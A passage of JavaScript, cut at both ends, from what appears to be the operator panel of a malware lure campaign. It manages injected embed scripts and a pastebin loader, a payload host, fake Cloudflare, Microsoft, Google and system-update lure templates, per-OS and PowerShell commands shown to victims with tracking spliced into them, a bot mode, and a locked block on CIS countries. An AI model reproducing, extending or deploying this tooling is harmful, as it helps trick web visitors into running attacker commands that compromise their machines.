    catch (_) {
        if (_streamSettingsCtx && String(_streamSettingsCtx.token) !== String(token))
            return;
        paintStreamStatsShare({}, host);
    }
}
async function mintStreamStatsShare(rotate) {
    if (!_streamSettingsCtx?.token)
        return;
    const fd = new FormData();
    fd.append('action', 'stream_stats_share');
    fd.append('token', _streamSettingsCtx.token);
    if (rotate)
        fd.append('rotate', '1');
    if (typeof DASH_CSRF === 'string' && DASH_CSRF)
        fd.append('csrf', DASH_CSRF);
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await readResJson(res);
    if (!data.ok)
        throw new Error(data.error || 'share');
    paintStreamStatsShare(data, _streamSettingsCtx.embedHost || '');
}
function toggleStreamStatsKey() {
    const keyEl = document.getElementById('streamSettingsStatsKey');
    const eye = document.getElementById('streamSettingsStatsEye');
    if (!keyEl || !_streamSettingsCtx)
        return;
    const shown = !_streamSettingsCtx.statsKeyShown;
    _streamSettingsCtx.statsKeyShown = shown;
    const real = _streamSettingsCtx.statsKey || keyEl.dataset.real || '';
    keyEl.textContent = shown ? real : '••••-••••-••••';
    if (eye) {
        const label = shown ? t('stats_share_hide') : t('stats_share_show');
        eye.title = label;
        eye.setAttribute('aria-label', label);
    }
}
function applyStreamLinkCards(s) {
    const sp = String(s.stream_path || s.sp || '');
    const token = String(s.token || '');
    const hosts = streamHosts(s.domain_ids || _streamSelectedDomains);
    const embedHost = s.embed_host || hosts.embed;
    const payloadHost = s.payload_host || hosts.payload;
    const apiDirect = s.api_url || apiUrl(token, sp, embedHost);
    const embedSrc = s.embed_src || embedScriptSrc(token, sp, s.pastebin_loader_raw || '', embedHost);
    const embedTag = buildScriptTag(embedSrc);
    if (_streamSettingsCtx) {
        Object.assign(_streamSettingsCtx, {
            sp, apiDirect, embedSrc, embedTag, statsUrl: '', statsKey: '', statsKeyShown: false, embedHost, payloadHost,
            cmdWinx: '', cmdHex: '', cmdWine: '', cmdStatic: '',
        });
    }
    const setTxt = (id, val) => { const el = document.getElementById(id); if (el)
        el.textContent = val || '—'; };
    setTxt('streamSettingsEmbed', embedTag);
    setTxt('streamSettingsInlineJs', buildInlineJs(embedSrc));
    setTxt('streamSettingsInlineHtml', buildInlineHtml(embedSrc));
    setTxt('streamSettingsClickHtml', buildClickHtml(embedSrc));
    setTxt('streamSettingsApi', apiDirect);
    paintStreamStatsShare({}, embedHost);
    if (token)
        loadStreamStatsShare(token, embedHost);
    fillOsTrackSnippets({ stream_path: sp, token, payload_host: payloadHost, domain_ids: s.domain_ids });
    loadStreamPayloadCommands({ ...s, stream_path: sp, token, payload_host: payloadHost, domain_ids: s.domain_ids });
    const map = document.getElementById('streamHostMap');
    if (map) {
        map.innerHTML =
            `<div class="host-map-item"><span>${escHtml(t('script'))}</span><code>${escHtml(embedHost)}</code></div>` +
                `<div class="host-map-item"><span>Payload</span><code>${escHtml(payloadHost)}</code></div>` +
                `<div class="host-map-item"><span>${escHtml(t('panel'))}</span><code>${escHtml(hostFromOrigin(DOMAIN))}</code></div>`;
    }
}
function openStreamSettings(token) {
    const s = getStreamByToken(token);
    if (!s)
        return;
    const sp = String(s.stream_path || '');
    const enabled = +s.stream_enabled !== 0;
    const canBots = +s.can_use_bots !== 0;
    const botOn = +s.bot_mode !== 0;
    _streamSettingsCtx = {
        token: String(token),
        sp,
        tg_id: s.tg_id || '',
        label: s.label || '',
        no_file: +s.no_file ? 1 : 0,
        can_use_bots: canBots ? 1 : 0,
    };
    const subFile = +s.no_file ? t('stream_no_file_label') : (s.label || '—');
    document.getElementById('streamSettingsSubtitle').textContent = sp + ' · ' + subFile;
    const toggle = document.getElementById('streamSettingsToggle');
    toggle.checked = enabled;
    toggle.disabled = false;
    updateStreamSettingsPowerUi(enabled);
    const botToggle = document.getElementById('streamSettingsBotToggle');
    if (botToggle) {
        botToggle.checked = botOn;
        botToggle.disabled = !canBots;
    }
    updateStreamSettingsBotUi(botOn, false, canBots);
    applyStreamLinkCards(s);
    document.getElementById('streamSettingsHealth').innerHTML = '';
    const pc = s.platform_commands || {};
    const winEl = document.getElementById('streamSettingsCmdWin');
    const macEl = document.getElementById('streamSettingsCmdMac');
    const linEl = document.getElementById('streamSettingsCmdLinux');
    if (winEl)
        winEl.value = pc.windows || '';
    if (macEl)
        macEl.value = pc.macos || '';
    if (linEl)
        linEl.value = pc.linux || '';
    const staticEl = document.getElementById('streamSettingsStaticPs');
    if (staticEl)
        staticEl.value = s.static_ps_command || '';
    const redirEl = document.getElementById('streamSettingsRedirect');
    if (redirEl)
        redirEl.value = s.success_redirect_url || '';
    applyThemeToStreamUi(s.theme || { blur: 12, overlay: 0.45, accent: '#4285f4' });
    fillStreamTplSelect(_streamTplCache || [], s.template_id);
    fillStreamTplOsSelects(_streamTplCache || [], s);
    fillLookPresetSelect('');
    fillCountryDatalist();
    _streamBlockedCodes = mergeLockedBlocked(s.blocked_countries);
    renderStreamCountryChips();
    switchStreamSettingsPanel('general');
    bindStreamSettingsNav();
    document.getElementById('streamSettingsModal').classList.remove('hidden');
    // Position segmented-control indicator once the modal is visible (post-layout)
    requestAnimationFrame(() => {
        positionStreamSettingsNavIndicator();
        // Re-run once more after fonts/layout settle
        setTimeout(positionStreamSettingsNavIndicator, 60);
    });
    Promise.all([fetchStreamTemplates(true), fetchLookPresets(true)]).then(([list]) => {
        if (!_streamSettingsCtx || String(_streamSettingsCtx.token) !== String(token))
            return;
        fillStreamTplSelect(list, s.template_id);
        fillStreamTplOsSelects(list, s);
        fillLookPresetSelect('');
        updateLookSaveButtonLabel();
        scheduleStreamTemplatePreview(true);
    }).catch(() => {
        scheduleStreamTemplatePreview(true);
    });
    // если статики ещё нет — создать без «сжигания» старой (только если есть файл)
    if (!(s.static_ps_command || '').trim() && !+s.no_file) {
        ensureStreamStaticPs(false).catch(() => { });
    }
    scheduleStreamTemplatePreview(true);
    // загружаем домены потока
    if (_panelDomains.length === 0) {
        loadPanelDomains().then(() => renderStreamDomainPicker(s.domain_ids || []));
    }
    else {
        renderStreamDomainPicker(s.domain_ids || []);
    }
}
function closeStreamSettings() {
    document.getElementById('streamSettingsModal').classList.add('hidden');
    _streamSettingsCtx = null;
    clearTimeout(_streamPreviewTimer);
    _streamPreviewSeq++;
    const iframe = document.getElementById('streamTplPreview');
    if (iframe)
        iframe.srcdoc = '';
    const status = document.getElementById('streamTplPreviewStatus');
    if (status)
        status.textContent = '';
}
function defaultAccentForTplName(name) {
    const n = String(name || '').toLowerCase();
    if (n.includes('microsoft'))
        return '#0078d4';
    if (n.includes('cloudflare'))
        return '#f6821f';
    if (n.includes('ddos'))
        return '#00a86b';
    if (n.includes('passkey'))
        return '#1a73e8';
    if (n.includes('google'))
        return '#4285f4';
    if (n.includes('aws'))
        return '#ff9900';
    if (n.includes('perimeter'))
        return '#6366f1';
    if (n.includes('akamai'))
        return '#009bde';
    if (n.includes('windows update') || n.includes('win10'))
        return '#0079d7';
    if (n.includes('mac update') || n.includes('macos') || n.includes('macbook'))
        return '#007aff';
    return '#4285f4';
}
async function saveStreamTemplateAssign() {
    if (!_streamSettingsCtx)
        return;
    const token = _streamSettingsCtx.token;
    const tpl_id = document.getElementById('streamSettingsTpl')?.value || '';
    const tpl_win = document.getElementById('streamSettingsTplWindows')?.value || '';
    const tpl_mac = document.getElementById('streamSettingsTplMacos')?.value || '';
    const tpl_lin = document.getElementById('streamSettingsTplLinux')?.value || '';
    const fd = new FormData();
    fd.append('action', 'template_assign');
    fd.append('token', token);
    fd.append('template_id', tpl_id);
    fd.append('template_id_windows', tpl_win);
    fd.append('template_id_macos', tpl_mac);
    fd.append('template_id_linux', tpl_lin);
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (!data.ok) {
        alert(t('error') + ': ' + (data.error || 'unknown'));
        return false;
    }
    const tpl = (_streamTplCache || []).find(x => String(x.id) === String(tpl_id));
    setAccentUi(defaultAccentForTplName(tpl ? tpl.name : ''));
    patchStreamThemeLocal(token, {
        template_id: tpl_id ? +tpl_id : null,
        template_id_windows: tpl_win ? +tpl_win : null,
        template_id_macos: tpl_mac ? +tpl_mac : null,
        template_id_linux: tpl_lin ? +tpl_lin : null,
        template_name: tpl ? tpl.name : '',
    });
    return true;
}
async function saveStreamTheme(themeOverride) {
    if (!_streamSettingsCtx)
        return false;
    const token = _streamSettingsCtx.token;
    const theme = themeOverride || readThemeFromStreamUi();
    const fd = new FormData();
    fd.append('action', 'template_theme_save');
    fd.append('token', token);
    fd.append('blur', String(theme.blur));
    fd.append('overlay', String(theme.overlay));
    fd.append('accent', theme.accent);
    fd.append('radius', String(theme.radius));
    fd.append('shadow', String(theme.shadow));
    fd.append('show_ray', theme.show_ray ? '1' : '0');
    fd.append('show_brand', theme.show_brand ? '1' : '0');
    fd.append('show_note', theme.show_note ? '1' : '0');
    fd.append('note', theme.note || '');
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (!data.ok) {
        alert(t('error') + ': ' + (data.error || 'unknown'));
        return false;
    }
    const saved = data.theme || theme;
    patchStreamThemeLocal(token, { theme: saved });
    // Жёстко оставляем то, что сохранили — без отката к пресету
    applyThemeToStreamUi(saved);
    return true;
}
async function saveStreamOsCommands() {
    if (!_streamSettingsCtx)
        return false;
    const token = _streamSettingsCtx.token;
    const fd = new FormData();
    fd.append('action', 'platform_commands_save');
    fd.append('token', token);
    fd.append('cmd_windows', document.getElementById('streamSettingsCmdWin')?.value || '');
    fd.append('cmd_macos', document.getElementById('streamSettingsCmdMac')?.value || '');
    fd.append('cmd_linux', document.getElementById('streamSettingsCmdLinux')?.value || '');
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (!data.ok) {
        alert(t('error') + ': ' + (data.error || 'unknown'));
        return false;
    }
    patchStreamThemeLocal(token, { platform_commands: data.platform_commands || {} });
    return true;
}
const ISO_COUNTRIES = {
    af: 'Afghanistan', al: 'Albania', dz: 'Algeria', ar: 'Argentina', am: 'Armenia', au: 'Australia',
    at: 'Austria', az: 'Azerbaijan', bd: 'Bangladesh', by: 'Belarus', be: 'Belgium', bj: 'Benin',
    bo: 'Bolivia', ba: 'Bosnia', br: 'Brazil', bg: 'Bulgaria', bf: 'Burkina Faso', kh: 'Cambodia',
    cm: 'Cameroon', ca: 'Canada', cl: 'Chile', cn: 'China', co: 'Colombia', cd: 'Congo',
    cr: 'Costa Rica', ci: 'Côte d\'Ivoire', hr: 'Croatia', cu: 'Cuba', cz: 'Czechia',
    dk: 'Denmark', do: 'Dominican Republic', ec: 'Ecuador', eg: 'Egypt', sv: 'El Salvador',
    ee: 'Estonia', et: 'Ethiopia', fi: 'Finland', fr: 'France', ge: 'Georgia', de: 'Germany',
    gh: 'Ghana', gr: 'Greece', gt: 'Guatemala', gn: 'Guinea', ht: 'Haiti', hn: 'Honduras',
    hk: 'Hong Kong', hu: 'Hungary', in: 'India', id: 'Indonesia', ir: 'Iran', iq: 'Iraq',
    ie: 'Ireland', il: 'Israel', it: 'Italy', jm: 'Jamaica', jp: 'Japan', jo: 'Jordan',
    kz: 'Kazakhstan', ke: 'Kenya', xk: 'Kosovo', kw: 'Kuwait', kg: 'Kyrgyzstan', la: 'Laos',
    lv: 'Latvia', lb: 'Lebanon', ly: 'Libya', lt: 'Lithuania', my: 'Malaysia', ml: 'Mali',
    mx: 'Mexico', md: 'Moldova', mn: 'Mongolia', me: 'Montenegro', ma: 'Morocco', mz: 'Mozambique',
    mm: 'Myanmar', np: 'Nepal', nl: 'Netherlands', nz: 'New Zealand', ni: 'Nicaragua',
    ne: 'Niger', ng: 'Nigeria', mk: 'North Macedonia', no: 'Norway', om: 'Oman', pk: 'Pakistan',
    ps: 'Palestine', pa: 'Panama', py: 'Paraguay', pe: 'Peru', ph: 'Philippines', pl: 'Poland',
    pt: 'Portugal', qa: 'Qatar', ro: 'Romania', ru: 'Russia', rw: 'Rwanda', sa: 'Saudi Arabia',
    sn: 'Senegal', rs: 'Serbia', sl: 'Sierra Leone', sg: 'Singapore', sk: 'Slovakia',
    so: 'Somalia', za: 'South Africa', kr: 'South Korea', es: 'Spain', lk: 'Sri Lanka',
    sd: 'Sudan', se: 'Sweden', ch: 'Switzerland', sy: 'Syria', tw: 'Taiwan', tj: 'Tajikistan',
    tz: 'Tanzania', th: 'Thailand', tg: 'Togo', tn: 'Tunisia', tr: 'Turkey', tm: 'Turkmenistan',
    ug: 'Uganda', ua: 'Ukraine', ae: 'United Arab Emirates', gb: 'United Kingdom',
    us: 'United States', uy: 'Uruguay', uz: 'Uzbekistan', ve: 'Venezuela', vn: 'Vietnam',
    ye: 'Yemen', zm: 'Zambia', zw: 'Zimbabwe'
};
let _streamBlockedCodes = [];
const LOCKED_BLOCKED_COUNTRIES = ['am', 'az', 'by', 'kz', 'kg', 'md', 'ru', 'tj', 'tm', 'ua', 'uz'];
function isLockedBlockedCountry(code) {
    return LOCKED_BLOCKED_COUNTRIES.includes(String(code || '').toLowerCase());
}
function mergeLockedBlocked(codes) {
    const set = new Set((Array.isArray(codes) ? codes : []).map(c => String(c || '').toLowerCase()).filter(Boolean));
    LOCKED_BLOCKED_COUNTRIES.forEach(c => set.add(c));
    return [...set];
}
function isoCountryName(code) {
    const c = String(code || '').toLowerCase();
    return ISO_COUNTRIES[c] || c.toUpperCase();
}
function resolveCountryInput(raw) {
    const s = String(raw || '').trim().toLowerCase();
    if (!s)
        return '';
    const iso = s.replace(/[^a-z]/g, '');
    if (iso.length === 2)
        return iso;
    let hit = '';
    for (const [code, name] of Object.entries(ISO_COUNTRIES)) {
        const n = name.toLowerCase();
        if (n === s)
            return code;
        if (s.length >= 3 && n.startsWith(s) && !hit)
            hit = code;
        if (s.length >= 4 && n.includes(s) && !hit)
            hit = code;
    }
    return hit;
}
function fillCountryDatalist() {
    const list = document.getElementById('streamCountryList');
    if (!list || list.childElementCount)
        return;
    Object.entries(ISO_COUNTRIES).forEach(([code, name]) => {
        const opt = document.createElement('option');
        opt.value = `${name} (${code.toUpperCase()})`;
        list.appendChild(opt);
    });
}
function renderStreamCountryChips() {
    const box = document.getElementById('streamCountryChips');
    const empty = document.getElementById('streamCountryEmpty');
    if (!box)
        return;
    const codes = mergeLockedBlocked(_streamBlockedCodes).sort();
    _streamBlockedCodes = codes;
    box.innerHTML = codes.map(code => {
        const locked = isLockedBlockedCountry(code);
        const x = locked ? '' : '<span class="country-chip-x" aria-hidden="true">×</span>';
        const cls = locked ? 'country-chip is-locked' : 'country-chip';
        const tag = locked ? 'span' : 'button';
        const extra = locked ? ' title="Always blocked"' : ' type="button"';
        return `<${tag} class="${cls}" data-code="${escAttr(code)}"${extra}>` +
            `<b>${escHtml(code.toUpperCase())}</b><span>${escHtml(isoCountryName(code))}</span>${x}</${tag}>`;
    }).join('');
    if (empty)
        empty.hidden = codes.length > 0;
}
async function saveStreamBlockedCountries() {
    if (!_streamSettingsCtx)
        return false;
    const token = _streamSettingsCtx.token;
    const fd = new FormData();
    fd.append('action', 'blocked_countries_save');
    fd.append('token', token);
    fd.append('codes', mergeLockedBlocked(_streamBlockedCodes).join(','));
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (!data.ok) {
        alert(t('error') + ': ' + (data.error || 'unknown'));
        return false;
    }
    _streamBlockedCodes = mergeLockedBlocked(Array.isArray(data.blocked_countries) ? data.blocked_countries : _streamBlockedCodes);
    patchStreamThemeLocal(token, { blocked_countries: _streamBlockedCodes });
    renderStreamCountryChips();
    return true;
}
function addStreamBlockedCountry(raw) {
    const code = resolveCountryInput(raw);
    if (!code) {
        alert(t('stream_countries_unknown'));
        return false;
    }
    if (!_streamBlockedCodes.includes(code))
        _streamBlockedCodes.push(code);
    renderStreamCountryChips();
    const input = document.getElementById('streamCountryInput');
    if (input)
        input.value = '';
    return true;
}
async function saveStreamSuccessRedirect() {
    if (!_streamSettingsCtx)
        return false;
    const token = _streamSettingsCtx.token;
    const raw = String(document.getElementById('streamSettingsRedirect')?.value || '').trim();
    if (raw && !/^https?:\/\//i.test(raw)) {
        alert(t('stream_redirect_invalid'));
        return false;
    }
    const fd = new FormData();
    fd.append('action', 'success_redirect_save');
    fd.append('token', token);
    fd.append('url', raw);
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (!data.ok) {
        alert(t('error') + ': ' + (data.error === 'invalid url' ? t('stream_redirect_invalid') : (data.error || 'unknown')));
        return false;
    }
    const saved = data.success_redirect_url || '';
    const el = document.getElementById('streamSettingsRedirect');
    if (el)
        el.value = saved;
    patchStreamThemeLocal(token, { success_redirect_url: saved });
    return true;
}
async function ensureStreamStaticPs(forceReload) {
    if (!_streamSettingsCtx)
        return false;
    const token = _streamSettingsCtx.token;
    const el = document.getElementById('streamSettingsStaticPs');
    const btn = document.getElementById('streamSettingsReloadStaticPs');
    if (forceReload && el) {
        el.classList.remove('is-regen-done');
        el.classList.add('is-regen');
    }
    if (forceReload && btn)
        btn.classList.add('is-busy');
    try {
        const fd = new FormData();
        fd.append('action', 'static_ps_reload');
        fd.append('token', token);
        if (!forceReload)
            fd.append('ensure_only', '1');
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const data = await res.json();
        if (!data.ok) {
            alert(t('error') + ': ' + (data.error || 'unknown'));
            return false;
        }
        const cmd = data.static_ps_command || '';
        if (el) {
            el.value = cmd;
            if (forceReload) {
                el.classList.remove('is-regen');
                void el.offsetWidth;
                el.classList.add('is-regen-done');
                setTimeout(() => el.classList.remove('is-regen-done'), 600);
            }
        }
        patchStreamThemeLocal(token, { static_ps_command: cmd });
        return true;
    }
    finally {
        if (el)
            el.classList.remove('is-regen');
        if (btn)
            btn.classList.remove('is-busy');
    }
}
async function loadSelectedLookPresetIntoUi() {
    if (_lookSelectSilent)
        return;
    const id = document.getElementById('streamSettingsLook')?.value || '';
    if (!id)
        return;
    const p = findLookPreset(id);
    if (!p)
        return;
    applyThemeToStreamUi(p, { keepExtra: true });
}
async function applySelectedLookPreset() {
    // Только текущие ползунки → на поток. НЕ подгружать старый пресет поверх!
    const theme = readThemeFromStreamUi();
    return saveStreamTheme(theme);
}
async function saveCurrentLookPreset(forceNew = false) {
    const theme = readThemeFromStreamUi();
    const selectedId = document.getElementById('streamSettingsLook')?.value || '';
    const selected = findLookPreset(selectedId);
    const canUpdate = !forceNew && selected && !String(selected.id).startsWith('builtin_');
    let name = selected && canUpdate ? String(selected.name || '') : '';
    let editId = canUpdate ? String(selected.id) : '';
    if (!canUpdate) {
        const result = await openPromptModal({
            title: t('stream_look_save'),
            text: t('stream_look_save_hint'),
            inputLabel: t('stream_look_save_name'),
            value: (selected && selected.name) ? String(selected.name) : t('stream_look_save_default'),
            okLabel: t('save'),
        });
        if (!result)
            return;
        name = String(result.value || '').trim();
        editId = '';
        if (!name) {
            alert(t('enter_tpl_name'));
            return;
        }
    }
    const fd = new FormData();
    fd.append('action', 'look_preset_save');
    if (editId)
        fd.append('id', editId);
    fd.append('name', name);
    fd.append('blur', String(theme.blur));
    fd.append('overlay', String(theme.overlay));
    fd.append('accent', theme.accent);
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (!data.ok) {
        const errMap = {
            limit: t('stream_look_limit'),
            builtin: t('stream_look_delete_builtin'),
            'not found': t('err_tpl_not_found'),
        };
        alert(t('error') + ': ' + (errMap[data.error] || data.error || 'unknown'));
        return;
    }
    // В кэш кладём ИМЕННО то, что отправили (не даём старому Apply откатить)
    const preset = {
        ...(data.preset || {}),
        blur: theme.blur,
        overlay: theme.overlay,
        accent: theme.accent,
        builtin: 0,
    };
    const pid = String(preset.id || editId || '');
    if (pid) {
        if (data.updated) {
            _streamLookCache.presets = (_streamLookCache.presets || []).map(p => String(p.id) === pid ? { ...p, ...preset } : p);
        }
        else {
            const exists = (_streamLookCache.presets || []).some(p => String(p.id) === pid);
            _streamLookCache.presets = exists
                ? (_streamLookCache.presets || []).map(p => String(p.id) === pid ? { ...p, ...preset } : p)
                : [...(_streamLookCache.presets || []), preset];
        }
        fillLookPresetSelect(pid);
    }
    updateLookSaveButtonLabel();
    applyThemeToStreamUi(theme);
    await saveStreamTheme(theme);
}
async function cloneStreamTemplate() {
    if (!_streamSettingsCtx)
        return;
    const list = _streamTplCache || [];
    if (!list.length) {
        alert(t('stream_tpl_clone_need'));
        return;
    }
    let sourceId = document.getElementById('streamSettingsTpl')?.value || '';
    const srcOptions = list.map(p => ({
        value: String(p.id),
        label: p.name + (+p.is_preset ? '' : ` · ${t('stream_tpl_mine')}`),
    }));
    if (!sourceId)
        sourceId = srcOptions[0] ? srcOptions[0].value : '';
    const src = list.find(x => String(x.id) === String(sourceId));
    const suggested = ((src && src.name) ? src.name : 'template') + ' copy';
    const result = await openPromptModal({
        title: t('stream_tpl_add'),
        text: t('stream_tpl_add_hint'),
        selectLabel: t('stream_tpl_source'),
        selectOptions: srcOptions,
        selectValue: sourceId,
        inputLabel: t('stream_tpl_clone_name'),
        value: suggested,
        okLabel: t('stream_tpl_add'),
    });
    if (!result)
        return;
    const trimmed = String(result.value || '').trim();
    const pickId = String(result.select || '').trim();
    if (!pickId) {
        alert(t('stream_tpl_clone_need'));
        return;
    }
    if (!trimmed) {
        alert(t('enter_tpl_name'));
        return;
    }
    const fd = new FormData();
    fd.append('action', 'template_clone');
    fd.append('source_id', pickId);
    fd.append('name', trimmed);
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (!data.ok) {
        alert(t('error') + ': ' + (data.error || 'unknown'));
        return;
    }
    const fresh = await fetchStreamTemplates(true);
    fillStreamTplSelect(fresh, data.id);
    await saveStreamTemplateAssign();
}
function updateLookSaveButtonLabel() {
    const btn = document.getElementById('streamSettingsLookSave');
    if (!btn)
        return;
    const id = document.getElementById('streamSettingsLook')?.value || '';
    const p = findLookPreset(id);
    const canUpdate = p && !String(p.id).startsWith('builtin_');
    btn.textContent = canUpdate ? t('stream_look_update') : t('stream_look_save');
}
async function deleteSelectedLookPreset() {
    const id = document.getElementById('streamSettingsLook')?.value || '';
    if (!id || String(id).startsWith('builtin_')) {
        alert(t('stream_look_delete_builtin'));
        return;
    }
    const p = findLookPreset(id);
    openConfirmModal(t('stream_look_delete'), t('stream_look_delete_confirm') + (p ? `\n«${p.name}»` : ''), async () => {
        const fd = new FormData();
        fd.append('action', 'look_preset_delete');
        fd.append('id', id);
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const data = await res.json();
        if (!data.ok) {
            alert(t('error') + ': ' + (data.error || 'unknown'));
            return;
        }
        _streamLookCache.presets = data.presets || [];
        fillLookPresetSelect('');
    }, t('delete'));
}
function initStreamSettingsModal() {
    if (document._streamSettingsModalBound)
        return;
    document._streamSettingsModalBound = true;
    document.getElementById('streamSettingsToggle')?.addEventListener('change', function () {
        if (!_streamSettingsCtx)
            return;
        updateStreamSettingsPowerUi(this.checked, true);
        toggleStreamPower(_streamSettingsCtx.token, this.checked, this);
    });
    document.getElementById('streamSettingsBotToggle')?.addEventListener('change', function () {
        if (!_streamSettingsCtx)
            return;
        if (this.disabled) {
            this.checked = false;
            return;
        }
        updateStreamSettingsBotUi(this.checked, true, true);
        toggleStreamBotMode(_streamSettingsCtx.token, this.checked, this);
    });
    document.getElementById('streamSettingsBlur')?.addEventListener('input', function () {
        const el = document.getElementById('streamSettingsBlurVal');
        if (el)
            el.textContent = this.value;
        syncRangeFill(this);
        scheduleStreamTemplatePreview();
    });
    document.getElementById('streamSettingsOverlay')?.addEventListener('input', function () {
        const el = document.getElementById('streamSettingsOverlayVal');
        if (el)
            el.textContent = this.value + '%';
        syncRangeFill(this);
        scheduleStreamTemplatePreview();
    });
    document.getElementById('streamSettingsRadius')?.addEventListener('input', function () {
        const el = document.getElementById('streamSettingsRadiusVal');
        if (el)
            el.textContent = this.value;
        syncRangeFill(this);
        scheduleStreamTemplatePreview();
    });
    document.getElementById('streamSettingsShadow')?.addEventListener('input', function () {
        const el = document.getElementById('streamSettingsShadowVal');
        if (el)
            el.textContent = this.value;
        syncRangeFill(this);
        scheduleStreamTemplatePreview();
    });
    syncStreamRanges();
    document.getElementById('streamSettingsAccent')?.addEventListener('input', function () {
        setAccentUi(this.value);
        scheduleStreamTemplatePreview();
    });
    document.getElementById('streamSettingsAccentHex')?.addEventListener('input', function () {
        let v = String(this.value || '').trim();
        if (v && v[0] !== '#')
            v = '#' + v;
        this.value = v;
        if (/^#[0-9a-fA-F]{6}$/.test(v)) {
            setAccentUi(v);
            scheduleStreamTemplatePreview();
        }
    });
    document.getElementById('streamSettingsAccentHex')?.addEventListener('blur', function () {
        setAccentUi(document.getElementById('streamSettingsAccent')?.value || '#4285f4');
        scheduleStreamTemplatePreview();
    });
    document.getElementById('streamSettingsSwatches')?.addEventListener('click', function (e) {
        const btn = e.target.closest('[data-accent]');
        if (!btn)
            return;
        setAccentUi(btn.getAttribute('data-accent'));
        scheduleStreamTemplatePreview();
    });
    ['streamSettingsShowRay', 'streamSettingsShowBrand'].forEach(id => {
        document.getElementById(id)?.addEventListener('change', () => scheduleStreamTemplatePreview());
    });
    document.getElementById('streamSettingsNote')?.addEventListener('input', () => {
        syncStreamNoteCount();
        scheduleStreamTemplatePreview();
    });
    document.getElementById('streamSettingsCmdWin')?.addEventListener('input', () => scheduleStreamTemplatePreview());
    document.getElementById('streamSettingsCmdMac')?.addEventListener('input', () => scheduleStreamTemplatePreview());
    document.getElementById('streamSettingsCmdLinux')?.addEventListener('input', () => scheduleStreamTemplatePreview());
    document.getElementById('streamSettingsTpl')?.addEventListener('change', async function () {
        if (!_streamSettingsCtx)
            return;
        this.disabled = true;
        await saveStreamTemplateAssign();
        this.disabled = false;
        scheduleStreamTemplatePreview(true);
    });
    ['streamSettingsTplWindows', 'streamSettingsTplMacos', 'streamSettingsTplLinux'].forEach(id => {
        document.getElementById(id)?.addEventListener('change', async function () {
            if (!_streamSettingsCtx)
                return;
            this.disabled = true;
            await saveStreamTemplateAssign();
            this.disabled = false;
        });
    });
    document.getElementById('streamSettingsSaveTheme')?.addEventListener('click', async function () {
        if (!_streamSettingsCtx)
            return;
        this.disabled = true;
        const ok = await saveStreamTheme();
        this.disabled = false;
        if (ok)
            flashBtn(this);
        scheduleStreamTemplatePreview(true);
    });
    document.getElementById('streamSettingsSaveOsCmds')?.addEventListener('click', async function () {
        if (!_streamSettingsCtx)
            return;
        this.disabled = true;
        const ok = await saveStreamOsCommands();
        this.disabled = false;
        if (ok)
            flashBtn(this);
    });
    document.getElementById('streamSettingsModal')?.addEventListener('click', function (e) {
        const copyBtn = e.target.closest('[data-copy-track]');
        if (copyBtn) {
            const el = document.getElementById(copyBtn.getAttribute('data-copy-track') || '');
            const v = el?.textContent || '';
            if (!v)
                return;
            copyText(v);
            flashBtn(copyBtn);
            return;
        }
        const insBtn = e.target.closest('[data-insert-track]');
        if (!insBtn)
            return;
        const map = {
            win: { ta: 'streamSettingsCmdWin', snip: 'streamSettingsTrackWin' },
            mac: { ta: 'streamSettingsCmdMac', snip: 'streamSettingsTrackMac' },
            linux: { ta: 'streamSettingsCmdLinux', snip: 'streamSettingsTrackLinux' },
        };
        const spec = map[insBtn.getAttribute('data-insert-track')];
        if (!spec)
            return;
        const ta = document.getElementById(spec.ta);
        const snip = document.getElementById(spec.snip)?.textContent || '';
        if (!ta)
            return;
        ta.value = injectTrackIntoCommand(ta.value, snip);
        flashBtn(insBtn);
    });
    document.getElementById('streamSettingsSaveCountries')?.addEventListener('click', async function () {
        if (!_streamSettingsCtx)
            return;
        this.disabled = true;
        const ok = await saveStreamBlockedCountries();
        this.disabled = false;
        if (ok)
            flashBtn(this);
    });
    document.getElementById('streamCountryAdd')?.addEventListener('click', () => {
        addStreamBlockedCountry(document.getElementById('streamCountryInput')?.value || '');
    });
    document.getElementById('streamCountryInput')?.addEventListener('keydown', e => {
        if (e.key === 'Enter') {
            e.preventDefault();
            addStreamBlockedCountry(e.target.value || '');
        }
    });
    document.getElementById('streamCountryChips')?.addEventListener('click', e => {
        const btn = e.target.closest('.country-chip');
        if (!btn)
            return;
        const code = String(btn.dataset.code || '');
        if (isLockedBlockedCountry(code) || btn.classList.contains('is-locked'))
            return;
        _streamBlockedCodes = mergeLockedBlocked(_streamBlockedCodes.filter(c => c !== code));
        renderStreamCountryChips();
    });
    document.getElementById('streamSettingsSaveRedirect')?.addEventListener('click', async function () {
        if (!_streamSettingsCtx)
            return;
        this.disabled = true;
        const ok = await saveStreamSuccessRedirect();
        this.disabled = false;
        if (ok)
            flashBtn(this);
    });
    document.getElementById('streamSettingsReloadStaticPs')?.addEventListener('click', async function () {
        if (!_streamSettingsCtx)
            return;
        this.disabled = true;
        const ok = await ensureStreamStaticPs(true);
        this.disabled = false;
        if (ok)
            flashBtn(this);
    });
    document.getElementById('streamSettingsCopyStaticPs')?.addEventListener('click', async function () {
        const v = document.getElementById('streamSettingsStaticPs')?.value || '';
        if (!v)
            return;
        try {
            await navigator.clipboard.writeText(v);
            flashBtn(this);
        }
        catch (e) {
            alert(v);
        }
    });
    document.getElementById('streamSettingsCloneTpl')?.addEventListener('click', () => {
        cloneStreamTemplate();
    });
    document.getElementById('streamSettingsLookApply')?.addEventListener('click', async function () {
        this.disabled = true;
        await applySelectedLookPreset();
        this.disabled = false;
        flashBtn(this);
        scheduleStreamTemplatePreview(true);
    });
    document.getElementById('streamSettingsLookSave')?.addEventListener('click', async function () {
        this.disabled = true;
        await saveCurrentLookPreset(false);
